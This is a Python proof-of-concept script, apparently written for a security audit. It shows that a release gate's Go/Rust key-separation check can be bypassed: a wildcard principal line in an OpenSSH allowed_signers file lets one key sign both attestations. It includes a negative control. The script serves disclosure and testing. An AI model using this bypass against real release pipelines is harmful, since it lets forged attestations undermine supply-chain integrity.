#!/usr/bin/env python3
"""
PoC 02 — Class I (HIGH / BLOCKER): RC1 Supply-Chain Gate Go/Rust Key-Separation Bypass via OpenSSH Wildcard Principal (F-02 / H5-06)

Spec Citation:
  - CONFORMANCE.md §4 (RC1 gate & D22-FIX-15) — Go and Rust clean-room attestations MUST be
    signed by distinct implementer principals holding disjoint SSH keys in `conformance/implementer-signers`,
    and MUST NOT reuse any release signer key from `ALLOWED_SIGNERS`.
Code Citation:
  - tools/verify_rc1_gate.py:395-427 (`parse_ssh_allowed_signers`) splits the principals column
    verbatim as literal dictionary keys (`imp_by_princ["*@impl.example"]`), whereas
    `tools/verify_rc1_gate.py:645-680` invokes `ssh-keygen -Y verify` which performs OpenSSH glob
    wildcard matching (`*` / `?`) on `allowed_signers` principals!

Exploit:
  - `conformance/implementer-signers` declares:
        go@impl.example   <DUMMY_KEY_GO>
        rust@impl.example <DUMMY_KEY_RUST>
        *@impl.example    <SINGLE_ATTACKER_KEY>
  - `verify_rc1_gate` checks:
      1. `p_go in imp_by_princ` and `p_rust in imp_by_princ` -> True
      2. `p_go != p_rust` ("go@impl.example" != "rust@impl.example") -> True
      3. `imp_by_princ[p_go].isdisjoint(imp_by_princ[p_rust])` ({DUMMY_GO} & {DUMMY_RUST} == ∅) -> True!
  - Yet `ssh-keygen -Y verify -I go@impl.example` AND `ssh-keygen -Y verify -I rust@impl.example`
    BOTH match `*@impl.example <SINGLE_ATTACKER_KEY>` and PASS when BOTH Go and Rust attestations
    are signed by ONE SINGLE SSH KEY (`<SINGLE_ATTACKER_KEY>`)!

Negative Control:
  - Listing the SAME `<SINGLE_ATTACKER_KEY>` directly under both `go@impl.example` and
    `rust@impl.example` (without the wildcard entry) is properly REJECTED with
    "share an SSH public key in implementer-signers".
"""

from __future__ import annotations

import json
import shutil
import subprocess
import sys
import tempfile
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import verify_rc1_gate as gate


def _gen_ssh_ed25519(tmp: Path, name: str) -> tuple[Path, str]:
    priv = tmp / name
    subprocess.run(
        ["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-C", name, "-f", str(priv)],
        check=True,
    )
    pub_parts = (priv.with_suffix(".pub")).read_text(encoding="utf-8").strip().split()
    return priv, f"{pub_parts[0]} {pub_parts[1]}"


def _ssh_sign(priv: Path, payload: bytes, namespace: str) -> str:
    proc = subprocess.run(
        ["ssh-keygen", "-Y", "sign", "-f", str(priv), "-n", namespace],
        input=payload,
        capture_output=True,
        check=True,
    )
    return proc.stdout.decode("utf-8")


def _build_fixture_repo(tmp: Path) -> tuple[Path, Path, str]:
    """Copy minimal required normative files into an isolated temp directory for verify_rc1_gate."""
    fake_repo = tmp / "repo"
    fake_repo.mkdir()
    for rel in ("spec", "schemas", "registry", "profiles", "vectors", "conformance"):
        src = REPO_ROOT / rel
        if src.exists():
            shutil.copytree(src, fake_repo / rel)
    for rel_f in ("CONFORMANCE.md", "OPEN-QUESTIONS.md"):
        src_f = REPO_ROOT / rel_f
        if src_f.exists():
            shutil.copy2(src_f, fake_repo / rel_f)

    # Create a synthetic canonical NDJSON artifact
    ndjson_path = tmp / "py.ndjson"
    ndjson_bytes = b'{"case":"c1","verdict":"ADMIT"}\n{"case":"c2","verdict":"REFUSE"}\n'
    ndjson_path.write_bytes(ndjson_bytes)
    return fake_repo, ndjson_path, "v1.0.0-draft.22"


def _write_manifest(
    fake_repo: Path,
    ndjson_path: Path,
    tag: str,
    *,
    go_key: Path,
    rust_key: Path,
    signers_text: str,
    rel_pub: str,
) -> None:
    (fake_repo / "ALLOWED_SIGNERS").write_text(f"release@relux.works {rel_pub}\n", encoding="utf-8")
    (fake_repo / "conformance" / "implementer-signers").write_text(signers_text, encoding="utf-8")

    norm_tree_sha = gate.compute_normative_tree_sha256(fake_repo)
    norm_content_sha = gate.compute_normative_content_sha256(fake_repo, tag)
    vec_tree_sha, vec_suites = gate.compute_vectors_digests(fake_repo)
    live_sha = gate._sha256_bytes((fake_repo / "conformance" / "traces-regtest" / "observed-traces.json").read_bytes())
    py_nd_bytes = ndjson_path.read_bytes()
    py_nd_sha = gate._sha256_bytes(py_nd_bytes)
    py_total = len(py_nd_bytes.splitlines())

    impls = []
    for lang, priv, princ, tc, commit in (
        ("go", go_key, "go@impl.example", "go1.23.0", "a" * 40),
        ("rust", rust_key, "rust@impl.example", "rustc 1.84.0", "b" * 40),
    ):
        payload = gate.canonical_attestation_payload(
            tag=tag,
            language=lang,
            repo_commit=commit,
            toolchain=tc,
            total_cases=py_total,
            canonical_ndjson_sha256=py_nd_sha,
            normative_tree_sha256=norm_tree_sha,
            normative_content_sha256=norm_content_sha,
            vectors_tree_sha256=vec_tree_sha,
            live_traces_sha256=live_sha,
        )
        sig_armored = _ssh_sign(priv, payload, gate.ATTESTATION_NAMESPACE)
        impls.append({
            "attestation_principal": princ,
            "attestation_sig": sig_armored,
            "canonical_ndjson_sha256": py_nd_sha,
            "language": lang,
            "repo_commit": commit,
            "status": "pass",
            "toolchain": tc,
            "total_cases": py_total,
        })

    manifest = {
        "implementations": impls,
        "live_traces_sha256": live_sha,
        "normative_content_sha256": norm_content_sha,
        "normative_tree_sha256": norm_tree_sha,
        "tag": tag,
        "vector_suite_sha256": vec_suites,
        "vectors_tree_sha256": vec_tree_sha,
    }
    (fake_repo / "conformance" / "independent-verification.json").write_text(
        json.dumps(manifest, indent=2, sort_keys=True) + "\n", encoding="utf-8"
    )


def main() -> None:
    with tempfile.TemporaryDirectory(prefix="seallink_poc02_") as td:
        tmp = Path(td)
        fake_repo, ndjson_path, tag = _build_fixture_repo(tmp)

        _, rel_pub = _gen_ssh_ed25519(tmp, "release_signer")
        _, dummy_go_pub = _gen_ssh_ed25519(tmp, "dummy_go_unused")
        _, dummy_rust_pub = _gen_ssh_ed25519(tmp, "dummy_rust_unused")
        single_priv, single_pub = _gen_ssh_ed25519(tmp, "single_attacker_key")

        # POSITIVE EXPLOIT:
        # Both Go and Rust attestations are signed by the SAME SINGLE SSH key (`single_priv`),
        # bypassing D22-FIX-15 dual-implementer key separation via `*@impl.example` wildcard line!
        wildcard_signers = (
            f"go@impl.example {dummy_go_pub}\n"
            f"rust@impl.example {dummy_rust_pub}\n"
            f"*@impl.example {single_pub}\n"
        )
        _write_manifest(
            fake_repo,
            ndjson_path,
            tag,
            go_key=single_priv,
            rust_key=single_priv,
            signers_text=wildcard_signers,
            rel_pub=rel_pub,
        )
        res_exploit = gate.verify_rc1_gate(root=fake_repo, tag=tag, ndjson_path=ndjson_path)
        assert res_exploit["tag"] == tag and res_exploit["py_total"] == 2, (
            f"Expected RC1 gate bypass to PASS, got {res_exploit}"
        )

        # NEGATIVE CONTROL:
        # Same single key listed directly under both principals without wildcard is properly rejected!
        direct_dup_signers = (
            f"go@impl.example {single_pub}\n"
            f"rust@impl.example {single_pub}\n"
        )
        _write_manifest(
            fake_repo,
            ndjson_path,
            tag,
            go_key=single_priv,
            rust_key=single_priv,
            signers_text=direct_dup_signers,
            rel_pub=rel_pub,
        )
        try:
            gate.verify_rc1_gate(root=fake_repo, tag=tag, ndjson_path=ndjson_path)
            raise AssertionError("Negative control unexpectedly passed!")
        except RuntimeError as exc:
            assert "share an SSH public key" in str(exc), f"Unexpected error: {exc}"
            ctrl_err = str(exc)

    print("[PASS] PoC 02 (F-02 / H5-06): CONFIRMED Class I exploit — ONE single SSH key passed BOTH Go & Rust")
    print("       clean-room attestations in verify_rc1_gate via OpenSSH wildcard principal '*@impl.example'!")
    print(f"       Exploit result: PASSED ({res_exploit['tag']}) | Negative control: REJECTED ({ctrl_err})")


if __name__ == "__main__":
    main()
